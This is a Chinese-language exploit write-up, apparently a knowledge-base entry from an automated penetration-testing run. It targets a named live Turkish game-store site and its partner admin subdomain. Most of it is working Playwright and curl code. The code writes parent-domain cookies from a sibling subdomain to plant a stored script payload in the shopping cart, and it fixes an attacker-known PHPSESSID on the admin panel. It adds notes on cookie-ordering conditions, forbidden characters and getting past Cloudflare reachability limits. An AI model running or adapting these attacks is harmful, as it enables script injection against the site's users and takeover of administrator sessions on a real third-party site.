# 跨子域 Cookie 注入 → 购物车存储型输出编码缺陷 + PHPSESSID 会话固定

目标形态：自研 PHP 商城（Cloudflare 前置），父域 `oyunfor.com`，业务子域 `www.oyunfor.com`（/sepetim 购物车）、`partner.oyunfor.com`（/panel/login 管理面板）、`livechat.oyunfor.com`（可直接打开的第三个源，实测 200）。

## 0. 一句话原理

购物车状态存在 **Cookie `InBasket`** 里（服务端下发、Path=/、非 HttpOnly、24h 过期），`/sepetim` 把其中 `productPrice` / `tutar` 原样拼进 HTML（`x 12.35<img src=x onerror=...> TL`）。
`InBasket` 没有额外的 host-only 绑定保护，而**任一 `*.oyunfor.com` 子域上的 JS 都能写 `Domain=.oyunfor.com` 的同名 Cookie**。于是"只能在自己会话里触发的反射/自伤"边界被打破：payload 由父域 Cookie 携带，受害者打开 /sepetim 即执行，成为**跨用户存储型脚本注入**。
同一手法写 `PHPSESSID`（同样 Domain=.oyunfor.com、同样非 HttpOnly）后，浏览器会把它发给 `partner.oyunfor.com`，面板服务端**不轮换、直接采纳**该 SID → 会话固定。

## 1. 前置条件

1. 能在**任意** `*.oyunfor.com` 子域执行 JS（或任何能让受害者浏览器写该域 Cookie 的原语）。实际可用投递点（同一 task 内已验证）：
   - `www` 购物车 `POST /basket/addBasket` 的 `tutar` 字段：`enctype=text/plain` 跨站表单零点击投递（见 kb `oyunfor-basket-tutar-stored-xss-textplain-form-csrf`）；
   - `www` `POST /basket/removeBasketProduct` 的 `productID` 反射（见 kb `oyunfor-basket-removebasketproduct-productid-reflect-textpla`）；
   - `partner` 子域 PhpSpreadsheet samples 的 log() 未编码回显（见 kb `phpspreadsheet-1.8.1-samples-basic-45_quadratic_equation_sol-cve-2024-45060`）。
2. `InBasket` 值需要是服务端能解析的百分号编码序列化串；**payload 里不能出现 `;` `,` `"` 空格**（这些会截断 Cookie / 破坏 JSON），其余字节全部 %XX 编码。本环境实测 806 字节的 InBasket 值无 `badchars`，可被 Chromium 正常接受。
3. **顺序条件（最容易踩坑）**：受害者浏览器里若已存在 host-only 的 `InBasket=...`（Path=/），且它在 Cookie 头里排在注入的父域 Cookie **之前**，PHP 取**首个**同名校验，payload 被忽略。已实测：
   - 先良性 InBasket、后注入 payload → /sepetim 干净（0 次命中）；
   - 先注入 payload、后良性 → /sepetim 渲染 4 处 payload（`ib_payload_first.body` vs `ib_benign_first.body`）。
   实操上要么在受害者首次访问 www 购物车之前完成注入，要么先让受害者会话里的残留 InBasket 过期/清掉（该 Cookie 仅 24h）。**因此注入源不要选 www 本身**（www 页面会顺手下发良性 InBasket），用 `livechat.oyunfor.com` 这类不下发 InBasket 的兄弟源。
4. 本环境出口不稳定：`/sepetim` 直连偶发失败，脚本需重试（示例里 10 次 × 2s）。

## 2. 步骤与请求

### 2.1 造 InBasket payload

拿服务端正常下发的 InBasket（`GET https://www.oyunfor.com/kayitol` 或任意页面观察 `set-cookie: InBasket=...`），把其中商品条目的 `productPrice` 与 `tutar` 替换为：

```
12.35<img src=x onerror=document.title='X1'>
```

再按 Cookie 安全字符集做百分号编码，得到 806 字节左右的值（存为 `inbasket_payload_value.txt`）。判定编码正确：值里不含 `; , " 空格`。

### 2.2 在兄弟子域写父域 Cookie，再回读 www /sepetim（Playwright）

```python
import os, json, time
from urllib.parse import urlparse
from playwright.sync_api import sync_playwright

PROXY = os.environ.get("HTTPS_PROXY") or os.environ.get("HTTP_PROXY") or ""
pu = urlparse(PROXY)
proxy_cfg = {"server": f"http://{pu.hostname}:{pu.port}"}
if pu.username:
    proxy_cfg["username"] = pu.username; proxy_cfg["password"] = pu.password

INB = open("inbasket_payload_value.txt").read().strip()
res = {"inb_len": len(INB), "badchars": [c for c in set(INB) if c in ';,"\\ ']}

with sync_playwright() as p:
    b = p.chromium.launch(headless=True, proxy=proxy_cfg, args=["--no-sandbox"])
    ctx = b.new_context(ignore_https_errors=True, user_agent=os.environ.get("ARTEX_UA"))
    pg = ctx.new_page()

    # 选一个不下发 InBasket 的兄弟子域做"已拿到 JS 执行"的落点
    pg.goto("https://livechat.oyunfor.com/index.php", wait_until="domcontentloaded", timeout=45000)
    js = """(v) => {
      document.cookie = "InBasket=" + v + "; domain=.oyunfor.com; path=/";
      return document.cookie.length;
    }"""
    res["set_ret"] = pg.evaluate(js, INB)   # 长度增长 = 浏览器接受；被拒则不变

    # 回读真实 www /sepetim，抓请求 Cookie 头并判定执行
    cap = {}
    def h(route, req):
        if "InBasket" in (req.headers.get("cookie") or ""):
            cap.setdefault("cookie", req.headers.get("cookie"))
        route.continue_()
    ctx.route("https://www.oyunfor.com/**", h)

    for i in range(10):
        try:
            r = pg.goto("https://www.oyunfor.com/sepetim", wait_until="domcontentloaded", timeout=45000)
            if r and r.status == 200:
                break
        except Exception:
            pass
        time.sleep(2)
    time.sleep(2)
    res["title"] = pg.title()                                    # 期望 "X1"
    res["img_in_dom"] = pg.evaluate("() => !!document.querySelector('img[onerror]')")
    res["payload_visible"] = pg.evaluate(
        "() => document.body.innerHTML.includes(\"onerror=document.title='X1'\")")
    res["cookie_header_has_inbasket"] = bool(cap.get("cookie"))
    b.close()
```

本环境结果（`inbasket_xdomain.json`）：`inb_len=806`、`badchars=[]`、`set_ret=815`（接受）、`sepetim_ok=true`、`title="X1"`、`img_in_dom=true`、`payload_visible=true`、请求头 cookie 含 `InBasket=%95%91KO%...`。

服务端下发的 InBasket 形态与 /sepetim 渲染位（`ib.body` / `w_sepetim.body`）：

```json
[{"productID":"6043-1","productName":"...","productPrice":"12.35<img src=x onerror=document.title='X1'>",
  "tutar":"12.35<img src=x onerror=document.title='X1'>", ...}]
```

```html
<div class="countPrice"><span class="text-danger">1</span> x
  <span class="text-dark">12.35<img src=x onerror=document.title='X1'> TL</span></div>
```

判据：真实 Chromium 打开 `https://www.oyunfor.com/sepetim` 后 `document.title === "X1"`（onerror 执行），且 DOM 出现 `img[onerror]`、body 内含未编码 payload。仅"body 里有字符串"不算，必须 title/DOM 被改写。

### 2.3 会话固定到 partner 面板

```python
# 同一 context：在兄弟子域写父域 PHPSESSID，然后访问 partner，只记录请求头
pg.goto("https://livechat.oyunfor.com/index.php", wait_until="domcontentloaded")
pg.evaluate("(sid)=>document.cookie='PHPSESSID='+sid+'; domain=.oyunfor.com; path=/'", "INJECTED_SID")

cap2 = {}
def h2(route, req):
    cap2["cookie"] = req.headers.get("cookie")   # 命中点：发往 partner 的 Cookie 头
    route.continue_()                            # 放行；源站可能 522/403，不影响取证
ctx.route("https://partner.oyunfor.com/**", h2)
try:
    pg.goto("https://partner.oyunfor.com/panel/login", wait_until="domcontentloaded")
except Exception:
    pass
# cap2["cookie"] 里应含 PHPSESSID=INJECTED_SID
# 若 partner 源真能渲染：pg.evaluate("document.cookie") 也能读到该值 → 非 HttpOnly
```

实测（`browser_scope.json`）：

- `partner_request_cookie_header` 尾部出现 `zzqmark=1; PHPSESSID=<INJECTED_SID>`（浏览器确实把父域 SID 发给了 partner）；
- `partner_doc_cookie` 里可读到同一 SID → **非 HttpOnly**，partner 源上的 JS 能读；
- 同一 Cookie 也会被发往 `livechat.oyunfor.com`（`livechat_request_cookie_header` 同样含注入 SID），影响面不止一个子域。

**"服务端不轮换地采纳"的判据**（curl 对照，`s26_*`）：

| 请求 | 响应 |
|---|---|
| 带注入 `PHPSESSID=<INJECTED_SID>` 打 partner 登录页 | 200 text/html，**无 `set-cookie: PHPSESSID`**，页面正常渲染 → 沿用调用方给的 SID |
| 无 Cookie 对照 | 200 + `set-cookie: PHPSESSID=<fresh>` → 只有新会话才下发 |

两条合起来即：partner 会接受一个攻击者已知的 SID 且不做轮换 = 会话固定。仅一次"无 Set-Cookie"不足以定论，必须有无 Cookie 对照。

### 2.4 同名 Cookie 顺序对照（判断为什么有时不触发）

```python
# 场景1：host-only 先建，父域后注入
ctx.add_cookies([{"name":"PHPSESSID","value":"hostonlyAAAA","domain":"partner.oyunfor.com","path":"/"}])
ctx.add_cookies([{"name":"PHPSESSID","value":"domainscopeBBBB","domain":".oyunfor.com","path":"/"}])
# 请求头：PHPSESSID=hostonlyAAAA; PHPSESSID=domainscopeBBBB

# 场景2：父域先注入，host-only 后建
ctx.add_cookies([{"name":"PHPSESSID","value":"domainscopeCCCC","domain":".oyunfor.com","path":"/"}])
ctx.add_cookies([{"name":"PHPSESSID","value":"hostonlyDDDD","domain":"partner.oyunfor.com","path":"/"}])
# 请求头：PHPSESSID=domainscopeCCCC; PHPSESSID=hostonlyDDDD
```

PHP 取**首个**同名校验，因此"注入早于受害者自身 Cookie"是命中必要条件（InBasket 与 PHPSESSID 都适用）。

## 3. 失败时的常见原因

- `/sepetim` 返回正常购物车但 title 没变：说明**良性 InBasket 排在前面**（受害者早已有 host-only InBasket，或注入源是 www 自身），或注入值被截断（出现 `; , "` 空格）、编码后长度异常。
- `document.cookie` 赋值后 `set_ret` 没增长：Chromium 拒绝（值里有非法字符 / 总长超限），或当前页面不是 `*.oyunfor.com` 源。
- partner 侧拿不到注入 SID：浏览器里已有 host-only `PHPSESSID` 且排在前面；或写入时漏了 `domain=.oyunfor.com`（默认是 host-only，不会跨子域）。
- 直接 curl `https://partner.oyunfor.com/panel/login` 得到 CF **522/403**：该子域当前公网 DNS 指向仅接受 Cloudflare 回源的源站，curl 直连打不通；应改为"浏览器里带上 Cookie 后由浏览器发请求 / 用 route 捕获请求头"来验证 SID 是否被采纳，或经主域 SNI + `Host: partner.oyunfor.com` 访问。这是**可达性限制**，不是漏洞不成立。
- 经代理池访问：偶发 200 但 body 是边缘页/挑战页，务必核对响应体是业务页面后再判。

## 4. 影响与边界

- 由只能自伤的反射/自触发升级为**跨用户存储型脚本注入**（Cookie 携带 payload，不依赖受害者自己的加购动作）；可读非 HttpOnly 的 `PHPSESSID`，进一步可做会话劫持/会话固定。
- 注入的 SID 被 partner 面板不轮换采纳 → 攻击者预置 SID 后等管理员登录，即可接管面板会话（具体"拿到管理员后台"仍取决于面板是否把该 SID 与登录态绑定，本条只到会话固定）。
- InBasket 仅 24h 过期，payload 生命周期有限；且受害者已有良性 InBasket 时会失效（顺序条件）。
- 跨子域写 Cookie 的通用前提：目标把会话/业务状态放在**父域 Cookie**且非 HttpOnly，且多个子域存在任意 JS 执行点。